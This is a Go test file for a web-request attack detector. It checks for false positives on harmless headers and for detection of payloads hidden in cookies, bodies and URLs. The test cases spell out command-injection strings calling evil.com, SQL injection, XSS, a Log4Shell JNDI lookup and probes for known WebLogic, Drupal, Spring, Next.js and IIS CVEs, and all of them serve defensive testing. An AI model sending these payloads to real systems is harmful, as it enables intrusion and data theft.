// Copyright (c) 2026 PhuongNA (@misecx). Licensed under GNU AGPL-3.0.

package detect

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestCookieAcceptForwardedAndMatrixParamsNoCmdInjectionFP(t *testing.T) {
	req := httptest.NewRequest(http.MethodGet, "/api/orders;id=123;jsessionid=ABC999?view=summary", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36")
	req.Header.Set("Accept", "text/html,application/xhtml+xml; q=0.9; id=html")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cookie", "theme=dark; id=5; cat=books; sh=1; nc=0; mode=cat; tab=id")
	req.Header.Set("Forwarded", "for=198.51.100.10; proto=https; id=edge01")

	if fs := Inspect(req, "", nil); len(fs) != 0 {
		t.Fatalf("benign cookies/headers/matrix params triggered false positives: %s", names(fs))
	}
}

func TestRealPayloadsInsideCookiesStillDetected(t *testing.T) {
	cases := []struct {
		name   string
		cookie string
		want   string
	}{
		{"encoded_semicolon_cmd", "session=foo%3Bcat%20/etc/passwd", "payload_cmd_injection"},
		{"bare_shell_segment", "session=abc; cat /etc/passwd", "payload_cmd_injection"},
		{"shell_arg_with_equals", "session=a; curl http://evil.com/?x=1", "payload_cmd_injection"},
		{"pipe_cmd_in_value", "session=abc|id", "payload_cmd_injection"},
		{"sqli_in_cookie", "user=admin' OR '1'='1", "payload_sqli"},
		{"xss_in_cookie", "note=<script>alert(1)</script>", "payload_xss"},
		{"jndi_in_cookie", "trace=${jndi:ldap://evil.example/a}", "payload_log4shell"},
	}
	for _, tc := range cases {
		req := httptest.NewRequest(http.MethodGet, "/", nil)
		req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		req.Header.Set("Accept", "text/html")
		req.Header.Set("Accept-Language", "en")
		req.Header.Set("Cookie", tc.cookie)
		if got := names(Inspect(req, "", nil)); !strings.Contains(got, tc.want) {
			t.Errorf("%s (%q): got %q, want %s", tc.name, tc.cookie, got, tc.want)
		}
	}
}

func TestInspectWithOptionsSkipBodyAndPayloadClasses(t *testing.T) {
	req := httptest.NewRequest(http.MethodPost, "/wp-json/wp/v2/posts", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
	req.Header.Set("Accept", "application/json")
	body := `{"content":"<script>console.log('preview')</script>"}`

	// Default Inspect flags XSS in body.
	if got := names(Inspect(req, body, nil)); !strings.Contains(got, "payload_xss") {
		t.Fatalf("expected payload_xss without options, got %q", got)
	}

	// SkipPayloadClasses{"xss": true} skips XSS (both regex and lexical) while still catching SQLi.
	if got := names(InspectWithOptions(req, body, nil, InspectOptions{
		SkipPayloadClasses: map[string]bool{"xss": true},
	})); strings.Contains(got, "payload_xss") {
		t.Fatalf("payload_xss should be skipped, got %q", got)
	}
	sqliBody := `{"content":"1' UNION SELECT username,password FROM users--"}`
	if got := names(InspectWithOptions(req, sqliBody, nil, InspectOptions{
		SkipPayloadClasses: map[string]bool{"xss": true},
	})); !strings.Contains(got, "payload_sqli") {
		t.Fatalf("expected payload_sqli when only xss skipped, got %q", got)
	}

	// SkipBodyInspect skips all body payloads while still checking headers/URL.
	if got := names(InspectWithOptions(req, sqliBody, nil, InspectOptions{
		SkipBodyInspect: true,
	})); strings.Contains(got, "payload_sqli") {
		t.Fatalf("body payload should be skipped when SkipBodyInspect=true, got %q", got)
	}

	// Alias mapping: jndi skips log4shell, nosqli skips nosql.
	reqAlias := httptest.NewRequest(http.MethodGet, "/?a=${jndi:ldap://x/a}&b[$ne]=1", nil)
	reqAlias.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
	reqAlias.Header.Set("Accept", "text/html")
	reqAlias.Header.Set("Accept-Language", "en")
	if got := names(InspectWithOptions(reqAlias, "", nil, InspectOptions{
		SkipPayloadClasses: map[string]bool{"jndi": true, "nosqli": true},
	})); got != "" {
		t.Fatalf("jndi/nosqli aliases not skipped: got %q", got)
	}
}

func TestStackCVEDetectors(t *testing.T) {
	newReq := func(method, target string) *http.Request {
		r := httptest.NewRequest(method, target, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "text/html")
		r.Header.Set("Accept-Language", "en")
		return r
	}

	// 1. WebLogic XMLDecoder SOAP body.
	rWL := newReq(http.MethodPost, "/wls-wsat/CoordinatorPortType")
	wlBody := `<soapenv:Envelope><soapenv:Header><work:WorkContext><java><object class="java.lang.ProcessBuilder"></object></java></work:WorkContext></soapenv:Header></soapenv:Envelope>`
	if got := names(Inspect(rWL, wlBody, nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("WebLogic XMLDecoder missed: %q", got)
	}

	// 1b. WebLogic CVE-2020-14882 double-encoded console traversal (+60 pts on first hit) & Coherence/Utils gadget.
	rWLCVE := newReq(http.MethodGet, "/console/css/%252e%252e%252fconsole.portal")
	wlFindings := Inspect(rWLCVE, "", nil)
	foundWLCVE := false
	for _, f := range wlFindings {
		if f.Name == "payload_stack_cve" && f.Points >= 60 {
			foundWLCVE = true
		}
	}
	if !foundWLCVE {
		t.Errorf("WebLogic CVE-2020-14882 expected payload_stack_cve >= 60 pts, got %+v", wlFindings)
	}
	rWLCoherence := newReq(http.MethodPost, "/console/console.portal")
	if got := names(Inspect(rWLCoherence, "_nfpb=true&handle=com.tangosol.coherence.mvel2.sh.ShellSession", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("WebLogic Coherence gadget missed: %q", got)
	}

	// 2. Drupalgeddon2.
	rDrupal := newReq(http.MethodPost, "/user/register?element_parents=account/mail/%23value")
	if got := names(Inspect(rDrupal, "mail[#post_render][]=exec", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("Drupalgeddon2 missed: %q", got)
	}

	// 3. Spring4Shell & Spring Cloud Function SpEL header.
	rSpring := newReq(http.MethodPost, "/greeting")
	if got := names(Inspect(rSpring, "class.module.classLoader.resources.context.parent=x", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("Spring4Shell missed: %q", got)
	}
	rSpEL := newReq(http.MethodPost, "/functionRouter")
	rSpEL.Header.Set("spring.cloud.function.routing-expression", "T(java.lang.Runtime).getRuntime()")
	if got := names(Inspect(rSpEL, "", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("Spring Cloud Function SpEL header missed: %q", got)
	}

	// 4. Next.js middleware auth bypass header (CVE-2025-29927 repeated chain fires; single benign proxy hop does NOT).
	rNextBenign := newReq(http.MethodGet, "/admin")
	rNextBenign.Header.Set("x-middleware-subrequest", "middleware")
	if got := names(Inspect(rNextBenign, "", nil)); strings.Contains(got, "payload_stack_cve") {
		t.Errorf("benign single Next.js x-middleware-subrequest hop triggered false positive: %q", got)
	}
	rNextBenignSrc := newReq(http.MethodGet, "/admin")
	rNextBenignSrc.Header.Set("x-middleware-subrequest", "src/middleware")
	if got := names(Inspect(rNextBenignSrc, "", nil)); strings.Contains(got, "payload_stack_cve") {
		t.Errorf("benign single src/middleware x-middleware-subrequest triggered false positive: %q", got)
	}
	rNext := newReq(http.MethodGet, "/admin")
	rNext.Header.Set("x-middleware-subrequest", "middleware:middleware:middleware:middleware:middleware")
	if got := names(Inspect(rNext, "", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("Next.js x-middleware-subrequest missed: %q", got)
	}

	// 5. IIS 8.3 shortname enumeration & NTFS ADS.
	rIIS1 := newReq(http.MethodGet, "/WEBCON~1*/.aspx")
	if got := names(Inspect(rIIS1, "", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("IIS 8.3 shortname missed: %q", got)
	}
	rIIS2 := newReq(http.MethodGet, "/web.config::$DATA")
	if got := names(Inspect(rIIS2, "", nil)); !strings.Contains(got, "payload_stack_cve") {
		t.Errorf("IIS NTFS ADS ::$DATA missed: %q", got)
	}

	// Skipping stack_cve suppresses all stack CVE detections.
	if got := names(InspectWithOptions(rNext, "", nil, InspectOptions{
		SkipPayloadClasses: map[string]bool{"stack_cve": true},
	})); strings.Contains(got, "payload_stack_cve") {
		t.Errorf("stack_cve skip failed: %q", got)
	}
}
